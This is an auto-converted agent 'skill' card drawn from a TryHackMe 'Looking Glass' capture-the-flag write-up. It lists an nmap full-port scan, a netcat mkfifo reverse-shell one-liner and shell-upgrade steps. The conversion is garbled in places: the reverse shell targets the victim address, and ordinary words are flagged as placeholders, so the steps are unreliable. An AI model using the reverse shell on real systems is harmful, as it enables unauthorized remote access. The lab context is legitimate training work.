---
id: challenge-looking-glass-80fe85
name: Looking Glass
description: Write-up for tryhackme room looking glass. Difficulty Level - Medium Start with Nmap scan As you can see it has a lot ports, apart from OpenSSH (port 22) from port 9000 to port 14000 it have a lot up ports. when we try to connect to the port we get some message. when randomly connecting to port message change from "Lower" to "Higher". So I'm guessing we need to connect to right port, we can easily narrow it down to right port. took some time to connect to right port when we connect it give some cipher text and ask for secret. The correct port is always changing so my port won't work for you. N
category: misc
triggers: [looking glass, encoding, unknown, looking, glass]
tools: [nmap, netcat, python, file, cyberchef]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-7747db0bd6f9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Looking Glass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-7747db0bd6f9.json` (`TECH-B8923D05C776695D`)
**Source validation:** `imported`

## When to use

- Looking Glass
- encoding
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -A -oN allport -p- $IP -T4
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 1234 >/tmp/f
```

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'

export TERM=xterm
( Press "CTRL + Z" it suspend terminal then enter last command )

stty raw -echo; fg
```

## Placeholders to review

`TERM`, `CTRL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
